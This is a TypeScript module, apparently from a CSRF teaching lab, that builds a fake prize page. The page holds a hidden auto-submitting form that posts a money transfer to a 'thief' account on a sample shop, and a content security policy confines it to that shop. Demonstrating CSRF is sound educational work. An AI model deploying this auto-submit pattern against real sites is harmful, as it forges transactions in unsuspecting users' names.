import { prizeHtml } from "../two-sites";
import { STOLEN_AMOUNT, THIEF, TRANSFER_PATH, type Version } from "./transfer";

/** Formulir tersembunyi yang terkirim sendiri. Tujuannya hanya bisa toko contoh. */
export function buildPrizePage(version: Version, visit: string, shopOrigin: string) {
	const fields = Object.entries({ version, visit, to: THIEF, amount: STOLEN_AMOUNT });
	return {
		csp: `default-src 'none'; script-src 'unsafe-inline'; style-src 'unsafe-inline'; form-action ${shopOrigin}; frame-src ${shopOrigin}; frame-ancestors ${shopOrigin}`,
		html: prizeHtml(`<iframe name="hidden"></iframe>
<form method="post" action="${shopOrigin}${TRANSFER_PATH}" target="hidden">${fields.map(([name, value]) => `<input type="hidden" name="${name}" value="${value}">`).join("")}</form>
<script>document.forms[0].submit()</script>`),
	};
}
